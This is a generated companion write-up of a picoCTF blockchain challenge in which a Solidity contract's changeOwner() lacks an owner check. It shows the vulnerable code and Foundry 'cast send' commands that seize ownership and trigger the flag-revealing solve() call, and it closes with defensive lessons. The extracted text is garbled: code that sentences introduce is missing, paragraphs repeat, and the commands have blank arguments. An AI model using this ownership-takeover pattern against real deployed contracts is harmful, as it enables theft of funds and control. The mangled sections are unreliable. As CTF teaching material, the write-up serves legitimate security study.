# Access Control

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E5305DB791B0C584`
> Repository: La-Salle-Cyber-Security/PicoCTF-Writeups-2026-LSCSC
> Original path: Blockchain/access_control.md
> Source: https://github.com/La-Salle-Cyber-Security/PicoCTF-Writeups-2026-LSCSC/blob/d7983165cb1784b022a2faaf485b62fcc30280e2/Blockchain/access_control.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

We've created a simple contract to store a secret flag. But you currently are not the owner of the contract... Only the owner of the contract should be able to access it. The challenge provides: an Ethereum RPC node a deployed smart contract a funded player wallet The goal is to exploit the contract's access control logic to retrieve the flag.

## Concept

Examining the Solidity source code reveals the ownership logic: Normally, ownership-changing functions include a restriction such as: However, no such restriction exists in this contract. This means any user can call changeOwner() and set themselves as the owner.

## Objective

Reproduce the documented solution for Access Control and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Initial Analysis
- Initial Analysis (command 2)
- Step 1 — Take Ownership
- Step 2 — Trigger Flag Reveal

## Phases

### analysis: Initial Analysis

Examining the Solidity source code reveals the ownership logic: Normally, ownership-changing functions include a restriction such as: However, no such restriction exists in this contract. This means any user can call changeOwner() and set themselves as the owner.

Documented artifact:
address public owner;

function changeOwner(address _newOwner) public {
    address oldOwner = owner;
    owner = _newOwner;
    emit OwnerChanged(oldOwner, _newOwner);
}

**Expected:** reveals the ownership logic: Normally, ownership-changing functions include a restriction such as: However, no such restriction exists in this contract.

### analysis: Initial Analysis (command 2)

Examining the Solidity source code reveals the ownership logic: Normally, ownership-changing functions include a restriction such as: However, no such restriction exists in this contract. This means any user can call changeOwner() and set themselves as the owner.

Documented artifact:
require(msg.sender == owner);

**Expected:** reveals the ownership logic: Normally, ownership-changing functions include a restriction such as: However, no such restriction exists in this contract.

### analysis: Step 1 — Take Ownership

Using cast from the Foundry toolkit, call the vulnerable function: Since the function has no access control, ownership is transferred successfully.

Documented artifact:
cast send  \
"changeOwner(address)" \
 \
--rpc-url  \
--private-key

### flag_recovery: Step 2 — Trigger Flag Reveal

Now call the function that reveals the flag: The contract emits an event containing the flag.

Documented artifact:
cast send  \
"solve()" \
--rpc-url  \
--private-key

**Expected:** reveals the flag: The contract emits an event containing the flag.

## Lessons Learned

- Smart contracts must enforce strict access control.
- Functions that modify privileged state (such as ownership) must verify the caller.
- A missing require(msg.sender == owner) check allows anyone to become the owner.
- This vulnerability demonstrates a classic broken access control flaw in Solidity.

## Source

- Repository: `La-Salle-Cyber-Security/PicoCTF-Writeups-2026-LSCSC`
- Path: `Blockchain/access_control.md`
- Commit: `d7983165cb1784b022a2faaf485b62fcc30280e2`
- URL: https://github.com/La-Salle-Cyber-Security/PicoCTF-Writeups-2026-LSCSC/blob/d7983165cb1784b022a2faaf485b62fcc30280e2/Blockchain/access_control.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
